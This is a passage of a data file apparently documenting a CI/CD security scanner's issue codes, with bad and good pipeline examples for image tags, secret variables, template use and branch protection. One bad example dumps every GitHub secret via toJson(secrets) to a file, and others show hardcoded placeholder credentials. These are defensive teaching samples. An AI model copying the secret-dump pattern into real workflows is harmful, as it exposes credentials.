        "To accept one image on a forbidden tag, for example an internal tool only published as `latest`, list it in `exemptImages` instead of turning the control off. It is then skipped by ISSUE-102 and ISSUE-103 while it uses one of the forbidden tags; its other tags are still checked. See [Exempting an image](/docs/cli/controls-index#exempting-an-image).",
      ],
      relatedCodes: ["ISSUE-101"],
    },
    github: {
      title: "Forbidden container image tag",
      category: "CI/CD Container Images",
      severity: "medium",
      controlName: "Container images must not use forbidden reference",
      controlConfigKey: "containerImageMustNotUseForbiddenTags",
      description:
        "A job's `container:` image, or the image of one of its `uses: docker://…` steps, is referenced by a forbidden tag (e.g. `latest`, `dev`, `main`).",
      impact:
        "Mutable tags can move between runs. A `latest` tag that passed today's job might point at a different image tomorrow, including a compromised one, without any change to the workflow file.",
      remediation:
        "Pin the image to an immutable version tag, or better yet to a digest (see ISSUE-103).",
      badExample: `# .github/workflows/build.yml: ❌ Uses "latest"
jobs:
  build:
    runs-on: ubuntu-latest
    container:
      image: node:latest
    steps:
      - run: npm ci && npm test`,
      badExampleCaption: "`latest` is mutable, so the image can change underneath you.",
      goodExample: `# .github/workflows/build.yml: ✅ Specific version
jobs:
  build:
    runs-on: ubuntu-latest
    container:
      image: node:20.18.1
    steps:
      - run: npm ci && npm test`,
      goodExampleCaption: "Specific minor + patch version pinned for reproducibility.",
      tips: [
        "Forbidden tags default to `latest`, `dev`, `staging`, `main`, `master`. The list is part of the control's configuration.",
        "Docker pulls `latest` for an image written with neither tag nor digest (`container: node`, `uses: docker://alpine`), so Plumber reads it as `latest` and raises this issue when `latest` is forbidden.",
        "Pair with ISSUE-103 to require digest pinning on top of immutable tags.",
        "To accept one image on a forbidden tag, for example an internal tool only published as `latest`, list it in `exemptImages` instead of turning the control off. It is then skipped by ISSUE-102 and ISSUE-103 while it uses one of the forbidden tags; its other tags are still checked. See [Exempting an image](/docs/cli/controls-index#exempting-an-image).",
      ],
      relatedCodes: ["ISSUE-101", "ISSUE-103"],
    },
  },

  "ISSUE-201": {
    code: "ISSUE-201",
    gitlab: {
      title: "Unprotected variable",
      category: "CI/CD Variables",
      severity: "medium",
      productScope: "all",
      controlName: "CI/CD variables must be protected",
      controlConfigKey: "cicdVariablesMustBeProtected",
      description:
        "A variable can be used in CI/CD pipelines of all branches and tags, making its value exposed to all users in the project.",
      impact:
        "Unauthorized users can exploit unprotected variables, leading to potential security breaches. For example, if your deployment key is exposed on an unprotected branch, it could be used to deploy malicious code by a member with a low role on the project.",
      remediation:
        "Protect sensitive CI/CD variables to restrict their usage only to protected branches or tags.",
      badExample: `# GitLab project settings: ❌ Variable not protected
# Settings > CI/CD > Variables:
#
#   Key:       DEPLOY_KEY
#   Value:     -----BEGIN RSA PRIVATE KEY-----...
#   Protected: false   ← Any branch can use this
#   Masked:    true
#
# This variable is available in ALL pipelines, including
# those triggered by untrusted branches or members with
# low roles (e.g., Reporter, Developer).`,
      badExampleCaption: "The DEPLOY_KEY variable is not protected and can be used on any branch.",
      goodExample: `# GitLab project settings: ✅ Variable protected
# Settings > CI/CD > Variables:
#
#   Key:       DEPLOY_KEY
#   Value:     -----BEGIN RSA PRIVATE KEY-----...
#   Protected: true    ← Only available on protected branches/tags
#   Masked:    true`,
      goodExampleCaption: "Protecting the variable restricts its use to protected branches and tags only.",
      tips: [
        "Enable variable protection in GitLab under `Settings > CI/CD > Variables`.",
        "Protected variables are only injected into pipelines running on protected branches or tags.",
        "Combine with masking (see ISSUE-202) to also hide the value from logs.",
      ],
      relatedCodes: ["ISSUE-202"],
    },
  },

  "ISSUE-202": {
    code: "ISSUE-202",
    gitlab: {
      title: "Unmasked variable",
      category: "CI/CD Variables",
      severity: "medium",
      productScope: "all",
      controlName: "CI/CD variables must be masked",
      controlConfigKey: "cicdVariablesMustBeMasked",
      description:
        "A CI/CD variable stored in a GitLab project or group is not masked, causing its value to be exposed in pipeline logs.",
      impact:
        "Exposed variable values can result in unauthorized access to your sensitive data. For instance, if your database password is visible in logs, it can be exploited to gain direct database access.",
      remediation:
        "Mask the CI/CD variable to hide its value in logs.",
      badExample: `# GitLab project settings: ❌ Variable not masked
# Settings > CI/CD > Variables:
#
#   Key:    DATABASE_PASSWORD
#   Value:  MySecretP@ssw0rd!
#   Masked: false   ← Value will appear in job logs
#
# Job log output (anyone with access can read this):
#   $ echo $DATABASE_PASSWORD
#   MySecretP@ssw0rd!`,
      badExampleCaption: "The unmasked variable value appears in plain text in job logs.",
      goodExample: `# GitLab project settings: ✅ Variable masked
# Settings > CI/CD > Variables:
#
#   Key:    DATABASE_PASSWORD
#   Value:  MySecretP@ssw0rd!
#   Masked: true   ← Value is hidden in logs as [MASKED]
#
# Job log output (value is hidden):
#   $ echo $DATABASE_PASSWORD
#   [MASKED]`,
      goodExampleCaption: "Masking the variable hides its value in all pipeline logs.",
      tips: [
        "Enable masking in GitLab under **Settings > CI/CD > Variables**.",
        "GitLab requires masked values to meet certain format requirements (at least 8 characters, no spaces).",
        "For variables that cannot be masked due to format, consider using an external secrets manager.",
        "Combine with protection (see ISSUE-201) for full coverage.",
      ],
      relatedCodes: ["ISSUE-201"],
    },
  },

  "ISSUE-309": {
    code: "ISSUE-309",
    github: {
      title: "Workflow exposes all its secrets at once",
      category: "CI/CD Secrets",
      severity: "critical",
      controlName: "Workflows must not expose all secrets at once",
      controlConfigKey: "workflowMustNotExportEntireSecretsContext",
      description:
        "A GitHub Actions workflow serialises the whole `secrets` context with `toJson(secrets)` or `toJSON(secrets)` and pipes the result into a step's environment, `run:` script, or `with:` input. The resulting string contains every secret the job has access to (repository, organisation and environment) and travels through whatever downstream consumer the step passes it to (a third-party action, a remote server, a log line). Even with GitHub's automatic log redaction, a single `echo` of the JSON payload has been enough to leak tokens in past supply-chain incidents; a compromised reusable action sees them directly regardless of logging.",
      impact:
        "GitHub's redactor masks known secret strings in logs. A `toJson(secrets)` dump produces a single JSON value containing every secret as a substring of a larger string; the redactor does not recognise the wrapping and the secrets leak verbatim. The risk compounds when the dump is forwarded to anything outside GitHub's runtime: a curl, a docker run, a scratch file picked up by an artifact upload.",
      remediation:
        "Pass only the specific secrets the step needs, by name: `env: { TOKEN: ${{ secrets.NPM_TOKEN }} }`. If the step forwards credentials to a reusable workflow, name each one in the `secrets:` block of the call rather than using `toJson(secrets)` or `secrets: inherit`.",
      badExample: `# .github/workflows/deploy.yml: ❌ Aggregated secrets dump
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - env:
          ALL_SECRETS: \${{ toJson(secrets) }}
        run: echo "$ALL_SECRETS" > /tmp/sec.json && ./debug.sh /tmp/sec.json`,
      badExampleCaption: "The aggregated JSON appears unredacted in logs and on disk.",
      goodExample: `# .github/workflows/deploy.yml: ✅ Scoped per-secret
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - env:
          AWS_ACCESS_KEY_ID: \${{ secrets.AWS_ACCESS_KEY_ID }}
          AWS_SECRET_ACCESS_KEY: \${{ secrets.AWS_SECRET_ACCESS_KEY }}
        run: aws s3 sync . s3://my-bucket`,
      goodExampleCaption: "Each secret stays a separate, redactable string.",
      tips: [
        "Same shape as ISSUE-213 (github-context dump) but with secrets, so it is one severity higher.",
        "If you genuinely need to enumerate secrets (rare), do it inside an `environment:` with a required reviewer and revoke afterward.",
      ],
      status: "shipping",
      relatedCodes: ["ISSUE-213", "ISSUE-302", "ISSUE-303"],
    },
  },

  "ISSUE-301": {
    code: "ISSUE-301",
    gitlab: {
      title: "Secret leak in pipeline configuration",
      category: "CI/CD Secrets",
      severity: "critical",
      productScope: "cli",
      controlName: "Pipeline must not leak secrets in configuration",
      controlConfigKey: "pipelineMustNotLeakSecretsInConfig",
      description:
        "The resolved pipeline configuration contains a pattern that matches a hardcoded secret (API token, private key, password, or other credential) embedded directly in the YAML. Plumber resolved the full merged `.gitlab-ci.yml` (with every `include:` followed) and piped the result through [gitleaks](https://gitleaks.io); any high-confidence match against the rule catalog surfaced as an ISSUE-301 finding. The detected value never left the scanner: each finding's `preview` carried a redacted form with the first and last four characters visible and the middle replaced with asterisks.",
      impact:
        "Secrets committed to pipeline configuration are exposed to everyone with read access to the repository, appear in version history forever (rotation is the only fix, not deletion), and are forwarded to every runner that executes the pipeline. A leaked API key can enable unauthorised access to cloud services, data exfiltration, billing abuse, or lateral movement into production systems.",
      remediation:
        "Revoke and rotate the exposed secret immediately. Remove it from the YAML, then inject it securely as a masked, protected CI/CD variable (`Settings > CI/CD > Variables`) and reference it as `$MY_SECRET` in the pipeline. For production workloads, prefer an external secrets manager (HashiCorp Vault, AWS Secrets Manager, Doppler) over GitLab-managed variables.",
      badExample: `# .gitlab-ci.yml: ❌ Hardcoded secrets (CRITICAL)
deploy:
  stage: deploy
  script:
    - export AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE
    - export AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY
    - aws s3 sync . s3://my-bucket

api-call:
  variables:
    API_TOKEN: "ghp_exampleTokenHardcodedHere123"
  script:
    - curl -H "Authorization: token $API_TOKEN" https://api.example.com`,
      badExampleCaption: "Secrets hardcoded in .gitlab-ci.yml are visible to every project member and live in the commit history forever.",
      goodExample: `# .gitlab-ci.yml: ✅ Secrets injected via CI/CD variables
deploy:
  stage: deploy
  script:
    # AWS credentials injected from protected CI/CD variables
    - aws s3 sync . s3://my-bucket

api-call:
  script:
    - curl -H "Authorization: token $API_TOKEN" https://api.example.com

# In GitLab: Settings > CI/CD > Variables
# Add: AWS_ACCESS_KEY_ID, AWS_SECRET_ACCESS_KEY, API_TOKEN
# Set Protected: true, Masked: true for each`,
      goodExampleCaption: "Secrets stay in protected variables; the YAML is safe to share.",
      tips: [
        "If a secret was ever committed, treat it as compromised and rotate it immediately; deletion does not remove it from history.",
        "Pair with pre-commit hooks (`gitleaks protect --staged`) so the next leak is caught before it lands in git.",
      ],
      status: "removed",
      removedNote:
        "This control was removed from Plumber and no longer produces findings: secret detection is out of scope for the product, and the integration executed an external binary (gitleaks) during analysis. See the [security advisory GHSA-w2xj-4v44-6rqr](https://github.com/getplumber/plumber/security/advisories/GHSA-w2xj-4v44-6rqr) and [issue #310](https://github.com/getplumber/plumber/issues/310) for details. The ISSUE-301 code is retired and will not be reused.",
      relatedCodes: ["ISSUE-201", "ISSUE-202"],
    },
    github: {
      title: "Secret leak in workflow configuration",
      category: "CI/CD Secrets",
      severity: "critical",
      productScope: "cli",
      controlName: "Workflow must not leak secrets in configuration",
      controlConfigKey: "pipelineMustNotLeakSecretsInConfig",
      description:
        "A file under `.github/workflows/` contains a pattern that matches a hardcoded secret (API token, private key, password, or other credential) embedded directly in the YAML. Plumber piped every workflow file through [gitleaks](https://gitleaks.io); any high-confidence match against the rule catalog surfaced as an ISSUE-301 finding. The detected value never left the scanner: each finding's `preview` carried a redacted form with the first and last four characters visible and the middle replaced with asterisks.",
      impact:
        "Secrets committed to workflow files are exposed to every collaborator, every fork, and the entire commit history. Public repositories make the leak instantly indexable by attacker tooling; private repositories still expose it to every member of the org and every workflow that runs against the repo. Rotation is the only fix.",
      remediation:
        "Revoke and rotate the exposed secret immediately. Remove the literal from the workflow YAML, then inject it via repository or environment secrets and reference it as `${{ secrets.MY_SECRET }}`. Scope the reference to the smallest step that needs it; avoid passing it through job-level `env:` if a single step suffices.",
      badExample: `# .github/workflows/release.yml: ❌ Hardcoded token (CRITICAL)
jobs:
  publish:
    runs-on: ubuntu-latest
    env:
      SLACK_WEBHOOK: xoxb-EXAMPLE-EXAMPLE-redactedfortestingonly
      STRIPE_KEY: "sk_test_REDACTED_DOC_EXAMPLE_NOT_A_REAL_KEY"
    steps:
      - run: ./scripts/publish.sh`,
      badExampleCaption: "The Slack and Stripe tokens are visible to every member, fork and CI run touching this workflow.",
      goodExample: `# .github/workflows/release.yml: ✅ Repository / environment secrets
jobs:
  publish:
    runs-on: ubuntu-latest
    steps:
      - env:
          SLACK_WEBHOOK: \${{ secrets.SLACK_WEBHOOK }}
          STRIPE_KEY: \${{ secrets.STRIPE_KEY }}
        run: ./scripts/publish.sh

# In GitHub: Settings > Secrets and variables > Actions
# Add: SLACK_WEBHOOK, STRIPE_KEY (repository or environment-scoped)`,
      goodExampleCaption: "Each secret stays inside GitHub's vault and is masked in logs.",
      tips: [
        "Pair with pre-commit hooks (`gitleaks protect --staged`) and GitHub's push-protection rules so the next leak is caught before it lands on a branch.",
      ],
      status: "removed",
      removedNote:
        "This control was removed from Plumber and no longer produces findings: secret detection is out of scope for the product, and the integration executed an external binary (gitleaks) during analysis. See the [security advisory GHSA-w2xj-4v44-6rqr](https://github.com/getplumber/plumber/security/advisories/GHSA-w2xj-4v44-6rqr) and [issue #310](https://github.com/getplumber/plumber/issues/310) for details. The ISSUE-301 code is retired and will not be reused.",
      relatedCodes: ["ISSUE-203"],
    },
  },

  "ISSUE-401": {
    code: "ISSUE-401",
    gitlab: {
      title: "Hardcoded job",
      category: "Pipeline Composition",
      severity: "medium",
      controlName: "Pipeline must not contains hardcoded jobs",
      controlConfigKey: "pipelineMustNotIncludeHardcodedJobs",
      description:
        "A job in the pipeline configuration is hardcoded, increasing maintainability costs and introducing a risk of drifting from your organization's standards.",
      impact:
        "Hardcoded jobs make pipelines harder to maintain and adapt to changes. Moreover, they risk falling out of line with the organization's standards. For instance, if your security check job is hardcoded, you might miss the organization's security standards checks.",
      remediation:
        "Replace the hardcoded job in the project CI/CD configuration with a template or component inclusion.",
      badExample: `# .gitlab-ci.yml: ❌ Jobs defined directly (hardcoded)
stages:
  - test
  - build
  - deploy

test:
  stage: test
  image: python:3.12
  script:
    - pip install pytest
    - pytest tests/

build:
  stage: build
  image: docker:27
  script:
    - docker build -t $CI_REGISTRY_IMAGE .
    - docker push $CI_REGISTRY_IMAGE`,
      badExampleCaption: "All jobs are hardcoded: no reuse, no governance.",
      goodExample: `# .gitlab-ci.yml: ✅ Jobs from CI/CD components and includes
include:
  # CI/CD Component from the catalog
  - component: gitlab.com/components/sast/sast@1.2.0
  # Shared template from another project
  - project: my-org/ci-templates
    ref: v2.1.0
    file: /templates/docker-build.yml

stages:
  - test
  - build
  - deploy

# Only project-specific configuration remains
variables:
  DOCKER_IMAGE_NAME: my-app`,
      goodExampleCaption: "Jobs come from versioned components and templates.",
      tips: [
        "Browse the [GitLab CI/CD Catalog](https://gitlab.com/explore/catalog) for reusable components.",
        "Create shared templates in a dedicated project for organization-specific jobs.",
        "Some project-specific jobs may be acceptable. Discuss with your team what should be centralized.",
      ],
      relatedCodes: ["ISSUE-403", "ISSUE-404"],
    },
  },

  "ISSUE-403": {
    code: "ISSUE-403",
    gitlab: {
      title: "Outdated template",
      category: "Pipeline Composition",
      severity: "low",
      controlName: "Pipeline must use only up-to-date includes",
      controlConfigKey: "includesMustBeUpToDate",
      description:
        "An outdated template is used in the project CI/CD pipeline configuration.",
      impact:
        "Outdated templates may have known vulnerabilities or fall behind current standards. For example, if your security scan template is outdated, it might miss detecting recent threats.",
      remediation:
        "Update the template in your project CI/CD configuration file to the latest version to stay secure and aligned with current standards.",
      badExample: `# .gitlab-ci.yml - ❌ Uses outdated version
include:
  - component: gitlab.com/components/sast/sast@1.0.0
    # Latest available: 1.5.2

  - component: gitlab.com/components/secret-detection/secret-detection@2.1.0
    # Latest available: 2.4.1`,
      badExampleCaption: "Components are several versions behind the latest release.",
      goodExample: `# .gitlab-ci.yml: ✅ Uses latest versions
include:
  - component: gitlab.com/components/sast/sast@1.5.2

  - component: gitlab.com/components/secret-detection/secret-detection@2.4.1`,
      goodExampleCaption: "Components are up to date with the latest releases.",
      tips: [
        "Use Plumber regularly to detect outdated includes before they become a security risk.",
        "Consider using Renovate or Dependabot to automate version updates in your CI configuration.",
        "Check the CI Catalog changelog for breaking changes before updating major versions.",
      ],
      relatedCodes: ["ISSUE-401", "ISSUE-404"],
    },
  },

  "ISSUE-404": {
    code: "ISSUE-404",
    gitlab: {
      title: "Forbidden include version",
      category: "Pipeline Composition",
      severity: "medium",
      controlName: "Pipeline must not use forbidden ref in includes",
      controlConfigKey: "includesMustNotUseForbiddenVersions",
      description:
        "A CI/CD template in your pipeline is included using a version that is forbidden by your configuration.",
      impact:
        "Using forbidden tags can result in insecure templates running in your CI/CD pipelines or unexpected breaking changes. For instance, if you include a template using the `main` version (default branch of the source repository), it might pull a compromised, untested, or breaking template.",
      remediation:
        "Update the template include version to a version allowed by your Policy controls.",
      badExample: `# .gitlab-ci.yml: ❌ Uses forbidden version references
include:
  - component: gitlab.com/components/sast/sast@latest

  - project: my-org/ci-templates
    ref: main
    file: /templates/security.yml

  - component: gitlab.com/my-org/custom-scanner/scan@HEAD`,
      badExampleCaption: "`latest`, `main`, and `HEAD` are mutable and forbidden.",
      goodExample: `# .gitlab-ci.yml: ✅ Uses specific version tags
include:
  - component: gitlab.com/components/sast/sast@1.5.2

  - project: my-org/ci-templates
    ref: v2.1.0
    file: /templates/security.yml

  - component: gitlab.com/my-org/custom-scanner/scan@3.0.1`,
      goodExampleCaption: "Specific version tags ensure reproducible pipelines.",
      tips: [
        "Default forbidden versions: `latest`, `~latest`, `main`, `master`, `HEAD`.",
        "Set `defaultBranchIsForbiddenVersion: true` to also forbid using the project's default branch name.",
      ],
      relatedCodes: ["ISSUE-401", "ISSUE-403"],
    },
  },

  "ISSUE-405": {
    code: "ISSUE-405",
    gitlab: {
      title: "Missing required template",
      category: "Pipeline Composition",
      severity: "high",
      controlName: "Pipelines must include templates",
      controlConfigKey: "pipelineMustIncludeTemplate",
      description:
        "A required CI/CD template, as defined in your Policy controls, is missing in the project pipeline.",
      impact:
        "Missing templates result in insecure pipeline configurations that don't match your policy. For example, if your pipeline is missing a security scan template, vulnerabilities might go undetected.",
      remediation:
        "Include the missing template in the CI/CD pipeline configuration of the project.",
      badExample: `# .gitlab-ci.yml: ❌ Missing required template
include:
  - project: my-org/ci-templates
    ref: v2.1.0
    file: /templates/build.yml
  # Missing: /templates/security.yml (required by policy)`,
      badExampleCaption: "The security template is required but not included.",
      goodExample: `# .gitlab-ci.yml: ✅ All required templates included
include:
  - project: my-org/ci-templates
    ref: v2.1.0
    file: /templates/build.yml
  - project: my-org/ci-templates
    ref: v2.1.0
    file: /templates/security.yml`,
      goodExampleCaption: "Both required templates are included.",
      tips: [
        "Use the same expression syntax as components (`AND`, `OR`, parentheses).",
        "Templates are matched by their file path pattern.",
        "Coordinate with your platform team to know which templates are mandatory.",
      ],
      relatedCodes: ["ISSUE-406", "ISSUE-408"],
    },
  },

  "ISSUE-406": {
    code: "ISSUE-406",
    gitlab: {
      title: "Forbidden override of required template",
      category: "Pipeline Composition",
      severity: "medium",
      controlName: "Pipelines must include templates",
      controlConfigKey: "pipelineMustIncludeTemplate",
      description:
        "A required CI/CD template, as defined in your Policy controls, has been overridden in the project pipeline.",
      impact:
        "Overriding required templates can lead to insecure pipelines that bypass your policy. For example, overriding a SAST template might bypass mandatory checks.",
      remediation:
        "Remove overrides from the project CI/CD configuration. If overrides are relevant, include them in the required template or create a new one.",
      badExample: `# .gitlab-ci.yml: ❌ Overrides required template job
include:
  - project: my-org/ci-templates
    ref: v2.1.0
    file: /templates/security.yml

# Overrides the security-scan job from the template
security-scan:
  script:
    - echo "Security scan disabled for speed"
  when: manual`,
      badExampleCaption: "The template's security-scan job is overridden and made manual.",
      goodExample: `# .gitlab-ci.yml: ✅ Template included without overrides
include:
  - project: my-org/ci-templates
    ref: v2.1.0
    file: /templates/security.yml

# No local overrides: template jobs run as designed
# Use variables for customization:
variables:
  SECURITY_SCAN_LEVEL: "high"`,
      goodExampleCaption: "Template jobs run as designed, configuration via variables.",
      tips: [
        "Design templates with configurable variables so teams don't need to override jobs.",
        "Plumber shows exactly which job keys are overridden in the issue details.",
        "Consider making critical template jobs non-overridable by design.",
      ],
      relatedCodes: ["ISSUE-405", "ISSUE-409"],
    },
  },

  "ISSUE-501": {
    code: "ISSUE-501",
    gitlab: {
      title: "Branch protection missing",
      category: "Access and Authorization",
      severity: "critical",
      controlName: "Branch must be protected",
      controlConfigKey: "branchMustBeProtected",
      description:
        "A branch is not protected on the repository.",
      impact:
        "Unprotected branches are highly vulnerable to unauthorized modifications. For instance, any member can push malicious code directly to your production branch without any review or validation.",
      remediation:
        "Enable branch protection on the branch to restrict changes to authorized users only.",
      badExample: `# GitLab project settings: ❌ Branch not protected
# Branch "main" has no protection rules
# Anyone with Developer access can:
#   - Push directly
#   - Force push
#   - Delete the branch`,
      badExampleCaption: "The `main` branch has no protection, violating the policy.",
      goodExample: `# GitLab project settings: ✅ Branch properly protected
# Settings > Repository > Protected Branches:
#
#   Branch: main
#   Allowed to merge: Developers + Maintainers
#   Allowed to push: Maintainers
#   Allow force push: No
#   Code owner approval required: Yes`,
      goodExampleCaption: "Proper branch protection with restricted push access and code review requirements.",
      tips: [
        "Use `namePatterns` with wildcards to protect branch families (e.g., `release/*`).",
        "Set `minPushAccessLevel: 40` (Maintainer) to prevent developers from pushing directly.",
        "Enable `codeOwnerApprovalRequired` if you use a CODEOWNERS file.",
      ],
      relatedCodes: ["ISSUE-505"],
    },
    github: {
      title: "Branch protection missing",
      category: "Access and Authorization",
      severity: "critical",
      controlName: "Branch must be protected",
      controlConfigKey: "branchMustBeProtected",
      description:
        "A branch matching the configured protection patterns has no protection rule in either classic Branch Protection or any Repository or Organization Ruleset that covers it. Plumber reads both mechanisms and treats a branch as protected only when at least one of them applies.",
      impact:
        "Without protection on the matching branches, anyone with write access can push directly, force-push, rewrite history, or delete the branch. Required reviews, code-owner approvals, and status checks are all bypassed.",
      remediation:
        "This is a settings change in the GitHub web UI, not a code change. The control's configuration only tells Plumber which branches to check. Protect the branch through **either** mechanism: a **Repository Ruleset** (recommended for new setups) or **classic Branch Protection**. Plumber reads both and merges them, so a rule defined in one is enough to satisfy the policy.",
      remediationSteps: [
        {
          title: "Open **Settings > Rules > Rulesets** and click **New branch ruleset**.",
          detail:
            "Rulesets are the modern mechanism and are recommended here. Prefer the classic UI instead? Use **Settings > Branches > Add branch ruleset**, where the settings below map one-to-one.",
        },
        {
          title: "Name the ruleset and set **Enforcement status** to **Active**.",
          detail:
            "Disabled and evaluate-mode rulesets are ignored by Plumber; only an active ruleset counts as protection.",
        },
        {
          title: "Under **Target branches**, add every branch this policy covers.",
          detail:
            "Match the branches in your `namePatterns` (for example `main` and `release/*`). Use **Include by pattern** for wildcards like `release/*`.",
        },
        {
          title: "Enable **Restrict deletions** and **Block force pushes**.",
          detail: "This stops the branch from being deleted or having its history rewritten.",
        },
        {
          title: "Enable **Require a pull request before merging**.",
          detail:
            "Set **Required approvals** to at least 1, tick **Dismiss stale pull request approvals when new commits are pushed**, and, if you use a `CODEOWNERS` file, **Require review from Code Owners**.",
        },
        {
          title: "Optionally enable **Require status checks to pass** and add your checks.",
          detail: "For example `build`, `test`, and `codeql`, so failing pipelines can't be merged.",
        },
        {
          title: "Click **Create** to save the ruleset.",
          detail:
            "Re-run Plumber to confirm the finding clears. The branch is now protected and the policy is satisfied.",
        },
      ],
      tips: [
        "Plumber needs `Administration: Read` (fine-grained PAT) or `repo` scope (classic) to read protection rules at all. Without it the rule reports `partialControls` (abstain), not a pass.",
        "Classic Branch Protection and Rulesets are unioned. A code-owner-approval rule defined only in a Ruleset (no classic rule for the same branch) is still seen.",
        "Disabled or evaluate-mode rulesets are ignored automatically. Only enforced rulesets contribute to the effective configuration.",
        "`namePatterns` accepts glob patterns. Common: `[main, master, release/*, v*.*.*]`.",
        "Pair with ISSUE-505 for per-setting violations (force-push allowed, code-owner approvals missing, etc.).",
      ],
      relatedCodes: ["ISSUE-505"],
    },
  },

  "ISSUE-601": {
    code: "ISSUE-601",
    gitlab: {
      title: "Missing security policy source on project",
      category: "Security Source",
      severity: "critical",
      productScope: "all",
      controlName: "Project must have a security policy source",
      controlConfigKey: "projectMustHaveSecurityPolicySource",
      description:
        "The project does not directly link the expected GitLab security policy project: either none is linked, or the linked one differs from the configured expectation. The check looks at the project's own link only, so a security policy source inherited from a parent group is not detected.",
      impact:
        "Without a security policy source, your project may drift from your policy and become vulnerable to risks. For example, if your project lacks a defined security policy source, critical checks might not be enforced.",
      remediation:
        "Link the expected security policy project in `Settings > Security & Compliance > Policies` (or set it through the API) so its required checks are enforced. If your policies are enforced on a parent group and inherited, this project-scoped check will not see them: link at the project level too, or turn the control off.",
      badExample: `# GitLab project settings - ❌ No security policy source
# Secure > Security configuration > Security policy project:
#   (none)
#
# The project has no linked security policy project, meaning
# no security policies are enforced on this project.`,
      badExampleCaption: "No security policy project is linked to this GitLab project.",
      goodExample: `# GitLab project settings: ✅ Security policy source configured
# Secure > Security configuration > Security policy project:
#   my-org/security-policies
#
# The project is now linked to the organization's security
# policy repository, ensuring all security policies are enforced.`,
      goodExampleCaption: "The project is linked to the organization's security policy source.",
      tips: [
        "Create a dedicated security policy project in your organization to centralize all security policies.",
        "A policy source inherited from a parent group does not satisfy this control: the project must carry its own link.",
        "GitLab security policies require the Ultimate tier.",
        "The control ships disabled: enable it and set the expected policy project in the control's configuration.",
      ],
      relatedCodes: [],
    },
  },

  "ISSUE-422": {
    code: "ISSUE-422",
    github: {
      title: "Workflow has no explicit name",
      category: "Pipeline Composition",
      severity: "low",
      controlName: "Workflows must have an explicit name",
      controlConfigKey: "workflowsMustHaveExplicitName",
      description:
        "A workflow file has no top-level `name:` field, so GitHub falls back to the file path in the Actions UI, pull-request checks, required-status-check rules and audit logs.",
      impact:
        "Filename-as-display-name makes review and incident response harder: `test.yml`, `ci.yml` and `build.yml` all blur together in the Actions UI. Branch protection's `Required status checks` keys off the resolved name, so renames here trip CI in surprising ways.",
      remediation:
        "Add a human-readable top-level `name:` field to every workflow, and keep it stable so branch protections and required status checks keep matching after a rename.",
      badExample: `# .github/workflows/test.yml: ❌ No name
on: [push, pull_request]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - run: pytest`,
      badExampleCaption: "UI shows 'test.yml' (filename) instead of a meaningful label.",
      goodExample: `# .github/workflows/test.yml: ✅ Named
name: Unit tests
on: [push, pull_request]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - run: pytest`,
      goodExampleCaption: "UI shows 'Unit tests'; status checks reference that name.",
      tips: [
        "Keep the name short and stable, because branch protection rules reference it by exact string match.",
      ],
      status: "roadmap",
      relatedCodes: [],
    },
  },

  "ISSUE-423": {
    code: "ISSUE-423",
    github: {
      title: "Workflow file is not valid",
      category: "Pipeline Composition",
      severity: "low",
      controlName: "Workflow files must be valid",
      controlConfigKey: "workflowsMustBeValid",
      description:
        "A file under `.github/workflows` cannot be parsed as a workflow: an undefined YAML anchor, a duplicate key, a tab-indented block, a syntax error. GitHub shows such a file as an invalid workflow on the Actions tab and does not run it.",
      descriptionPoints: [
        "One finding per file, with the parser's own message (`unknown anchor 'checkout_with' referenced`, `line 7: mapping key \"runs-on\" already defined`).",
        "The other workflow files of the repository are analyzed and scored as usual. When every file is invalid there is nothing left to analyze: the controls that read the workflows show as not evaluated rather than passed, and only this finding and repository-level controls such as branch protection report a result. A file that could not be read or fetched is reported separately, as a collection problem, not as this finding.",
        "An empty file, or a file with no `jobs:` block, is not flagged, although GitHub may still refuse it.",
        "Only a YAML parse failure is reported. A file that is well-formed YAML but that GitHub still rejects is not flagged: a job without `runs-on`, an unterminated `${{ }}` expression, a `needs:` naming a job that does not exist. The Actions tab, or a linter such as actionlint, reports those.",
      ],
      impact:
        "Whatever that workflow was meant to do, a test suite, a security scan, a release gate, never happens, and nothing else in the repository notices: the file sits in `.github/workflows` looking like coverage it does not provide.",
      remediation:
        "Open the Actions tab and read the error GitHub reports for the file, then fix it. For an undefined anchor, define it in the same file before using it or inline the block: GitHub Actions resolves YAML anchors within one file only, and never merge keys. Confirm the workflow appears without the invalid-workflow banner once fixed.",
      badExample: `# .github/workflows/anchor-aliases.yml: ❌ the alias has no anchor in this file
name: Anchor Aliases
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.1.7
        with: *checkout_with
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.1.7
        with: *checkout_with`,
      badExampleCaption: "Plumber reports \"unknown anchor 'checkout_with' referenced\"; GitHub refuses the file and neither job ever runs.",
      goodExample: `# .github/workflows/anchor-aliases.yml: ✅ the anchor is defined before it is used
name: Anchor Aliases
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.1.7
        with: &checkout_with
          persist-credentials: false
          fetch-depth: 0
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.1.7
        with: *checkout_with`,
      goodExampleCaption: "The same anchor, defined once in the file and reused by alias.",
      tips: [
        "A duplicate key (`on:` twice, or `runs-on:` twice in one job) is refused too, even though many YAML parsers silently keep the last value. Keys are compared ignoring case, as GitHub does: `on:` next to `ON:`, or `FOO` next to `foo` under `env:`, is a duplicate.",
        "A YAML merge key (`<<: *anchor`) is not flagged: Plumber's parser resolves it, but GitHub Actions does not, so such a file can pass this control and still be refused by GitHub.",
        "With the control turned off, or absent from a full configuration without `extends`, the control shows as skipped and an invalid file degrades the run instead: the report says it could not be parsed and the score is withheld until it is fixed or the control is enabled.",
      ],
      relatedCodes: ["ISSUE-422"],
    },
  },

  "ISSUE-502": {
    code: "ISSUE-502",
    gitlab: {
      title: "Merge request approval rule is below the minimum level of approvals required",
      category: "Access and Authorization",
      severity: "high",
      productScope: "all",
      controlName: "MR approval rules must require a minimum number of approvals",
